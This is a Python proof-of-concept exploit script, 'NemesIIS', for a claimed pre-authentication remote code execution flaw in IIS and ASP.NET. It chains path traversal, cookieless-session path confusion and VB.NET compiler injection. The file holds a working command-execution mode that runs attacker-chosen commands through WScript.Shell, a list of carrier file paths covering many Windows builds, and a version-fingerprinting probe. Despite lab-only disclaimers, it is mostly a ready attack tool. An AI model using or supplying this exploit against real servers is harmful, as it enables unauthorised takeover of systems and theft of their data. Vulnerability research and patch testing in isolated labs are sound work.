#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS / CVE-2026-142748 - lab and PoC
========================================

USE ONLY ON SYSTEMS YOU OWN OR HAVE WRITTEN AUTHORIZATION TO TEST.
This script is built for an isolated lab (Kali -> Windows/IIS) and for
educational content.

What it does
------------
Sends ONE raw GET request (socket, no HTTP-client normalization) that chains
three flaws in IIS + ASP.NET Framework:

  Gadget A - "..." traversal on the legacy path (targetFramework < 4.6.2)
  Gadget B - path/query confusion in the cookieless session filter "/(X(A))/"
  Gadget C - VB.NET injection into the compiler's #ExternalSource("file")

The injected code runs in Shared Sub New (.cctor) before the PathInfo exception.
In check mode it writes "NEMESIIS-RCE:<hostname>" and the X-NemesIIS header.
In exec mode it runs a command via WScript.Shell and returns its stdout.

Examples
--------
  # just verify (does not run a command)
  python3 nemesiis.py --target http://192.168.56.20 --check

  # run whoami (command goes in the X-Cmd header, no size limit)
  python3 nemesiis.py --target http://192.168.56.20 --cmd "whoami"

  # command with slashes/spaces
  python3 nemesiis.py --target http://192.168.56.20 \
      --cmd "cmd /c dir C:\\inetpub\\wwwroot"

  # default lab carrier: C:\\poc\\carrier.aspx (created by setup_windows.ps1)
  python3 nemesiis.py --target http://192.168.56.20 --check

  # writeup variant: stock WinSxS default.aspx (on builds where it compiles)
  python3 nemesiis.py --target http://192.168.56.20 --check --stock

  # show the request without sending it (to paste into Burp Repeater)
  python3 nemesiis.py --target http://192.168.56.20 --check --dry-run

Credits: original research by Adam Kues / Searchlight Cyber; public PoCs by
dinosn (MIT) and stevenyu113228, adapted and unified here. Kit, banner and demo
by eduxcode (github.com/eduxcode).
"""

import argparse
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import uuid
from urllib.parse import urlsplit

# ---------------------------------------------------------------------------
# VB.NET injection constants
# ---------------------------------------------------------------------------
LS = chr(0x2028)  # LINE SEPARATOR -> line break in the generated VB code
LQ = chr(0x201C)  # curly quotes: open/close a VB string and are valid in a file name
RQ = chr(0x201D)  # closes #ExternalSource("...") and lets us break out of the string

HEADER_MARK = "X-NemesIIS"
HEADER_CMD = "X-Cmd"

# .aspx carrier the lab creates at C:\poc\carrier.aspx (see setup_windows.ps1).
# On Windows 11 25H2 the WinSxS default.aspx is a text file that depends on
# master pages and global resources, so it does not compile on its own and is
# not usable as a carrier. Any compilable .aspx reachable by the traversal
# works: what matters is that ASP.NET builds #ExternalSource with the injected
# path.
DEFAULT_CARRIER = "poc/carrier.aspx"

# Lab geometry (verified against the Windows 11 25H2 target):
#   s_count = 4 * traversals + 16
# The full map gave a perfect diagonal (trav=3 -> s=28/30, trav=4 -> s=32/34,
# ... trav=10 -> s=56/58). For the stock WinSxS default.aspx the offset changes
# (+24 instead of +16), which is why --s-count lets you tune it.
S_COUNT_OFFSET = 16

# ---------------------------------------------------------------------------
# Terminal UI - same style as nginx2root-lab
# (github.com/eduxcode/nginx2root-lab): gradient banner, [01] tags,
# thin rule and ✓ / ! / ✗ / → markers.
# ---------------------------------------------------------------------------
AUTHOR = "eduxcode"
AUTHOR_URL = "https://github.com/eduxcode"

BANNER_ART = r"""
 _   _ _____ __  __ _____ ____ ___ ___ ____
| \ | | ____|  \/  | ____/ ___|_ _|_ _/ ___|
|  \| |  _| | |\/| |  _| \___ \| | | |\___ \
| |\  | |___| |  | | |___ ___) | | | | ___) |
|_| \_|_____|_|  |_|_____|____/___|___|____/
""".strip("\n")

BANNER_SUB = "CVE-2026-142748  ·  IIS + ASP.NET pre-auth RCE  ·  by eduxcode"

ENABLED = not os.environ.get("NO_COLOR") and (
    sys.stdout.isatty() or bool(os.environ.get("FORCE_COLOR"))
)
RESET = "\033[0m"


def _c(code, text):
    return "\033[%sm%s%s" % (code, text, RESET) if ENABLED else text


def bold(t):    return _c("1", t)
def dim(t):     return _c("2", t)
def red(t):     return _c("38;5;203", t)
def green(t):   return _c("38;5;114", t)
def yellow(t):  return _c("38;5;221", t)
def blue(t):    return _c("38;5;75", t)
def magenta(t): return _c("38;5;213", t)
def cyan(t):    return _c("38;5;80", t)
def grey(t):    return _c("38;5;245", t)


def _rgb(r, g, b, text):
    return "\033[38;2;%d;%d;%dm%s%s" % (r, g, b, text, RESET)


def _gradient(text, row, rows):
    # vermelho (topo) -> ambar (base), igual ao banner do nginx2root-lab
    t = row / max(rows - 1, 1)
    return _rgb(255, int(40 + t * 165), int(60 + (1 - t) * 20), text)


def print_banner():
    lines = BANNER_ART.splitlines()
    width = max(max(len(line) for line in lines), len(BANNER_SUB))
    print()
    for i, line in enumerate(lines):
        pad = line.center(width)
        print(_gradient(pad, i, len(lines)) if ENABLED else pad)
    rule = "─" * width
    sub = BANNER_SUB.center(width)
    print(grey(rule))
    print(_c("38;5;249", sub) if ENABLED else sub)
    print(grey(rule))
    print()


def stage(number, title, detail=""):
    print()
    print("%s %s %s" % (bold(magenta("[%02d]" % number)),
                        bold(title.ljust(12)), detail))
    print(grey("     " + "─" * min(len(detail) + 18, 72)))


def ok(text):    print("     %s %s" % (green("✓"), text))
def warn(text):  print("     %s %s" % (yellow("!"), text))
def bad(text):   print("     %s %s" % (red("✗"), text))
def arrow(text): print("     %s %s" % (blue("→"), text))
def note(text):  print("       %s" % grey(text))

# Copies of the ASP.NET Web Administration Tool default.aspx inside WinSxS.
# On older builds the file is DCS-compressed and compiles as VB.NET; on
# Windows 11 25H2 it is plain text and depends on master/resources, so the
# lab uses its own carrier at C:\poc\carrier.aspx. The list is for --stock.
WINSXS_DIRS = (
    # x86 - Windows Server 2019/2016 and Windows Server 2022 (tested in VMs)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",  # 2022, 4.8
    # Windows Server 2025 / Windows 11 LTSC 2024 in-box 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11 in-box 4.8.1 (Microsoft's middle name)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers 4.6.2 - 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    # amd64 - same builds
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    # ARM64 - Windows 11 ARM64 and 4.8.1 installer
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)

# System.Web.dll versions that already contain the 2026-12-08 fix.
FIXED_BUILDS = {
    "4.8.1": (4, 8, 9366, 0),
    "4.8": (4, 8, 4813, 0),
    "4.7": (4, 7, 4152, 0),
}


def enc(s):
    """URL-encode only what is needed, keeping the segment short."""
    out = []
    for ch in s:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch == " ":
            out.append("%20")
        elif ch == "#":
            out.append("%23")
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("%%%02X" % ord(ch))
    return "".join(out)


def marker_body(nonce):
    """VB body that only proves execution: body + header, no command run."""
    return (
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + "NEMESIIS-R" + RQ + ")",
        "r.Write(" + LQ + "CE:" + RQ + ")",
        "r.Write(System.Environment.MachineName)",
        "r.Headers(" + LQ + HEADER_MARK + RQ + ")=" + LQ + nonce + RQ,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    )


def exec_body(nonce, cmd=None):
    """VB body that runs cmd (via X-Cmd by default) and returns stdout."""
    if cmd is None:
        source = "HttpContext.Current.Request.Headers(" + LQ + HEADER_CMD + RQ + ")"
    else:
        source = LQ + cmd + RQ
    tag = "NMS" + nonce[:4] + ":"
    return (
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        # Do NOT use "&o": in VB "&O" is the octal-literal prefix and the
        # compiler answers "BC30035: Syntax error". "&w" does not collide
        # with &H/&O/&B.
        "Dim w=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + source + ")",
        "r.Write(" + LQ + tag + RQ + "&w.StdOut.ReadAll())",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    )


def build_path(carrier, body, uniq, s_count=None, backtracks=14, traversals=4):
    """Build the full path with the three gadgets.

    The injected segment must stay <= 255 characters AFTER decoding
    (HTTP.sys UrlSegmentMaxLength). The uniq padding is fixed-size and random:
    Shared Sub New (.cctor) runs once per compilation unit, so every request
    needs a fresh virtual path.

    carrier: path of the .aspx relative to the drive root, using "/" (e.g.
    "poc/carrier.aspx" or "Windows/WinSxS/<dir>/default.aspx").

    traversals: how many "/..." before the carrier. From the webroot
    (C:\\inetpub\\wwwroot) to the drive root is 2; from there on the "..." are
    clamped at the root by legacy path handling.

    s_count: padding of the last segment. If None, uses the lab formula
    (4 * traversals + 16). The right value shifts the path into the window that
    triggers the legacy branch without blowing the URL limit.
    """
    if s_count is None:
        s_count = 4 * traversals + S_COUNT_OFFSET
    vb = LS.join(body)
    return (
        "/(X(A))/" + uniq + enc(vb)
        + "/..." * traversals
        + "/" + carrier.strip("/")
        + "/" + "s" * s_count
        # Gadget B: there are TWO backslashes before each ".." in the query.
        # With one backslash ASP.NET reduces the path and answers
        # "leading .." (500).
        + "/..?" + "\\\\.." * backtracks + "?x"
    )


def parse_target(target):
    parts = urlsplit(target if "://" in target else "http://" + target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("[-] invalid target: use http://IP or https://host")
    tls = parts.scheme == "https"
    port = parts.port or (443 if tls else 80)
    return parts.scheme, parts.hostname, port, tls


def send(host, port, tls, request, timeout, insecure=False):
    r"""Send the request over a raw socket to preserve \, .. and %-encoding."""
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            if insecure:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def build_request(host_header, path, extra_headers=()):
    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + host_header,
        "User-Agent: Mozilla/5.0 (NemesIIS lab)",
        "Accept: */*",
        "Connection: close",
    ]
    lines.extend(extra_headers)
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def split_response(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    return head, status, body


def explain_400(body):
    if b"Invalid URL" in body:
        return "http.sys rejected the URL (invalid URL)"
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS answered a bare 400: PATCHED build (2026-12-08 patch)"
    if b"maxUrlLength" in body:
        return "ASP.NET rejected on size before compiling (maxUrlLength)"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET rejected an invalid character in the path"
    if b"Runtime Error" in body:
        return "an application module failed on this URL"
    low = body.lower()
    if b"nginx" in low or b"tengine" in low:
        return "a proxy/WAF in front of IIS rejected it"
    if not body:
        return "empty body: a front-end/WAF rejected it before IIS"
    return None


def probe_build(host, port, tls, timeout, insecure):
    """Read the ASP.NET version from a detailed error on a missing page."""
    try:
        raw = send(host, port, tls, build_request(
            "%s:%d" % (host, port) if port not in (80, 443) else host,
            "/a%22b.aspx"), timeout, insecure)
    except OSError as exc:
        warn("build probe failed: %s" % exc)
        return None
    found = re.search(rb"ASP\.NET Version:\s*([\d.]+)", raw)
    return found.group(1).decode("ascii") if found else None


def describe_build(version):
    try:
        parts = tuple(int(p) for p in version.split("."))
    except ValueError:
        return "unclassified build: %s" % version
    parts = (parts + (0, 0, 0, 0))[:4]
    if parts[:2] == (4, 8) and parts[2] >= 9000:
        line = "4.8.1"
    elif parts[:2] == (4, 8):
        line = "4.8"
    elif parts[:2] == (4, 7):
        line = "4.7"
    elif parts[:2] == (4, 6):
        return "4.6 line (affected from 4.6.2 on); check the updates on the server"
    else:
        return "build outside the known range: %s" % version
    if parts >= FIXED_BUILDS[line]:
        return "ASP.NET %s - December 2026 patch installed (NOT vulnerable)" % version
    return "ASP.NET %s - BEFORE the December 2026 patch (vulnerable if the rest matches)" % version


def main():
    ap = argparse.ArgumentParser(
        description="NemesIIS (CVE-2026-142748) - PoC for an authorized lab",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Use only on systems you own or have written authorization to test.")
    ap.add_argument("--no-banner", action="store_true",
                    help="do not show the credits banner (good for scripts)")
    ap.add_argument("--target", required=True,
                    help="IIS IP/host: http://192.168.56.20, host:8080, https://...")
    mode = ap.add_mutually_exclusive_group()
    mode.add_argument("--check", action="store_true",
                      help="only proof of execution (NEMESIIS-RCE body + header); default")
    mode.add_argument("--cmd", metavar="CMD",
                      help="run CMD via WScript.Shell and print its stdout")
    ap.add_argument("--inline-cmd", action="store_true",
                    help="put the command inside the URL instead of the X-Cmd header "
                         "(no '/', ~255-byte limit)")
    ap.add_argument("--carrier", default=DEFAULT_CARRIER,
                    help="carrier .aspx path relative to the drive root "
                         "(default: %s)" % DEFAULT_CARRIER)
    ap.add_argument("--winsxs", action="append",
                    help="shortcut to use Windows/WinSxS/<dir>/default.aspx as the "
                         "carrier (repeatable)")
    ap.add_argument("--stock", action="store_true",
                    help="try the built-in list of WinSxS default.aspx")
    ap.add_argument("--arch", choices=["x86", "amd64", "arm64", "all"], default="all",
                    help="filter the --stock list (default: all)")
    ap.add_argument("--s-count", type=int, default=None,
                    help="padding of the last segment (default: 4*traversals+16)")
    ap.add_argument("--backtracks", type=int, default=14, help=argparse.SUPPRESS)
    ap.add_argument("--traversals", type=int, default=4, help=argparse.SUPPRESS)
    ap.add_argument("--timeout", type=float, default=20.0)
    ap.add_argument("--insecure", action="store_true", help="do not validate TLS")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the raw request and do not send it")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()

    if not args.no_banner:
        print_banner()

    scheme, host, port, tls = parse_target(args.target)
    host_header = host if port == (443 if tls else 80) else "%s:%d" % (host, port)
    exec_mode = args.cmd is not None
    if exec_mode and not args.inline_cmd:
        extra_headers = [HEADER_CMD + ": " + args.cmd]
    else:
        extra_headers = []

    if args.winsxs:
        carriers = ["Windows/WinSxS/%s/default.aspx" % w for w in args.winsxs]
    elif args.stock:
        carriers = ["Windows/WinSxS/%s/default.aspx" % w
                    for w in WINSXS_DIRS
                    if args.arch == "all" or w.startswith(args.arch + "_")]
        if not carriers:
            raise SystemExit("[-] no WinSxS candidate for arch=%s" % args.arch)
    else:
        carriers = [args.carrier]

    s_count = args.s_count if args.s_count is not None \
        else 4 * args.traversals + S_COUNT_OFFSET

    stage(1, "SETUP", "%s://%s:%d" % (scheme, host, port))
    arrow("mode       " + ("exec: " + args.cmd if exec_mode else "check"))
    if len(carriers) == 1:
        arrow("carrier    " + carriers[0])
    else:
        arrow("carrier    %d WinSxS candidate(s)" % len(carriers))
    arrow("geometry   trav=%d s=%d backtracks=%d" %
          (args.traversals, s_count, args.backtracks))

    nonce = uuid.uuid4().hex[:8]
    started = time.monotonic()
    rejects = forbidden = 0

    stage(2, "SEND", "%d request(s) · nonce %s" % (len(carriers), nonce))

    for idx, carrier in enumerate(carriers, 1):
        uniq = "".join(random.choices(string.ascii_letters, k=6))
        body = exec_body(nonce, None if not args.inline_cmd else args.cmd) if exec_mode \
            else marker_body(nonce)
        path = build_path(carrier, body, uniq, s_count, args.backtracks,
                          args.traversals)
        raw = build_request(host_header, path, extra_headers)

        seg = path.split("/")[2]
        decoded = __import__("urllib.parse").parse.unquote(seg)
        label = carrier.split("/")[-2] if carrier.startswith("Windows/WinSxS/") \
            else carrier
        arrow("[%d/%d] %s  %s" %
              (idx, len(carriers), cyan(label),
               grey("seg %d/%d bytes" % (len(decoded), 255))))
        if len(decoded) > 255:
            warn("decoded segment > 255; shorten the command or use --inline-cmd")
        if args.dry_run:
            note("raw request (to paste into Burp Repeater):")
            print()
            print(raw.decode("latin-1"))
            return

        try:
            resp = send(host, port, tls, raw, args.timeout, args.insecure)
        except OSError as exc:
            bad("network error: %s" % exc)
            continue

        head, status, rbody = split_response(resp)
        if args.verbose:
            note(status)
            note(repr(rbody[:300]))

        if exec_mode:
            tag = ("NMS" + nonce[:4] + ":").encode()
            if b"200" in status.encode() and tag in rbody:
                out = rbody.split(tag, 1)[1]
                stage(3, "RESULT", status)
                ok(bold(green("RCE confirmed")) + "  command executed on the target")
                if len(carriers) > 1:
                    arrow("carrier    " + carrier)
                rule = grey("     " + "─" * 60)
                print(rule)
                sys.stdout.write(out.decode("utf-8", "replace").rstrip("\n") + "\n")
                print(rule)
                return
        else:
            m = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", rbody)
            h = re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode() + rb"[ \t]*\r?$", head)
            if m or h:
                stage(3, "RESULT", status)
                ok(bold(green("VULNERABLE")) + "  pre-auth execution confirmed")
                if m:
                    arrow("body    NEMESIIS-RCE:" + yellow(m.group(1).decode("latin-1")))
                if h:
                    arrow("header  X-NemesIIS:" + yellow(nonce))
                if len(carriers) > 1:
                    arrow("carrier " + carrier)
                return

        if " 400 " in status:
            warn(status)
            why = explain_400(rbody)
            if why:
                note("→ " + why)
            rejects += 1
        else:
            note(status)
            rejects = 0
        forbidden = forbidden + 1 if " 403 " in status else 0
        if rejects >= 2:
            warn("two 400s in a row: the patched build rejects the URL; stopping")
            break
        if forbidden >= 3:
            warn("three 403s in a row: a filter/policy blocks the format; stopping")
            break

    if args.dry_run:
        return

    stage(3, "RESULT", "no candidate confirmed")
    bad("not confirmed across %d candidate(s) %s" %
        (idx, grey("(%.1fs)" % (time.monotonic() - started))))
    version = probe_build(host, port, tls, args.timeout, args.insecure)
    if version:
        arrow(describe_build(version))
    else:
        warn("no ASP.NET version in the error; check on Windows:")
        note("(Get-Item C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\System.Web.dll).FileVersion")
    arrow("check that the carrier exists and the app compiles .aspx:")
    note("Test-Path C:\\poc\\carrier.aspx")
    note("iisreset")
    arrow("if using the stock WinSxS default.aspx, tune the geometry:")
    note("--stock --s-count 40   (trav=4; on 25H2 the stock file does not compile)")
    sys.exit(1)


if __name__ == "__main__":
    main()
